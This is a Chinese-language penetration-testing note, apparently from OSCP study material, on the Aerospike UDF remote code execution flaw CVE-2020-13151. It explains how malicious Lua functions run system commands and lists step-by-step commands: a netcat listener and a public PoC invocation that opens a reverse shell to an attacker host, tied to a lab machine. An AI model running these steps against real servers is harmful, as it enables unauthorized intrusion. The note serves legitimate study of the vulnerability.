# 💥 Aerospike UDF 遠端代碼執行 (aerospike-rce)

本文件說明 Aerospike 資料庫自訂函數 (UDF) 漏洞 (CVE-2020-13151) 之成因、檢測方法與利用技巧。

---

## 🔍 漏洞成因與原理

Aerospike 是一款高效能 NoSQL 資料庫，支援使用者使用 Lua 語言編寫與註冊自訂函數 (User-Defined Functions, UDF)。

在 Aerospike 伺服器 5.1.0.1 之前的版本中，如果系統開啟了未保護的服務（或暴露於內部/外部 API），攻擊者只要能夠連線至 Aerospike 伺服器，即可透過官方或第三方 API 向伺服器註冊帶有系統命令執行（如 `os.execute` 或 `io.popen`）的惡意 Lua UDF 模組，並在執行資料庫查詢時觸發該自訂函數，以 Aerospike 服務運行者（如 `aero` 帳戶）的權限執行任意系統命令。

> [!NOTE]
> 漏洞編號為 **CVE-2020-13151**。利用前需確保本地 Python 環境中已安裝官方 `aerospike` client 套件。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
透過 API 端點（如 `/api/heartbeat`）或服務端點確認 Aerospike 服務狀態：
```bash
curl http://<TARGET_IP>/api/heartbeat
```

### 2. 環境準備與利用
1. **建立 Python 虛擬環境並安裝 aerospike 套件**：
   ```bash
   python3 -m venv aeroenv
   source aeroenv/bin/activate
   pip install aerospike
   ```
2. **開啟 Netcat 監聽器**：
   ```bash
   rlwrap nc -lvnp 443
   ```
3. **執行 CVE-2020-13151 POC 取得 Reverse Shell**：
   ```bash
   python3 CVE-2020-13151.py --ahost <TARGET_IP> --pythonshell --lhost <KALI_IP> --lport 443
   ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-A]]（對 `192.168.x.143` 主機進行目錄列舉發現 `/api/heartbeat` 運作著 Aerospike 服務，利用 CVE-2020-13151 註冊惡意 UDF 成功取得 `aero` 使用者權限 Shell）。

---

## 🔗 資料來源 (References)
* [CVE-2020-13151 PoC - Aerospike Server Host Command Execution (GitHub)](https://github.com/ByteMe1001/CVE-2020-13151-POC-Aerospike-Server-Host-Command-Execution-RCE-)
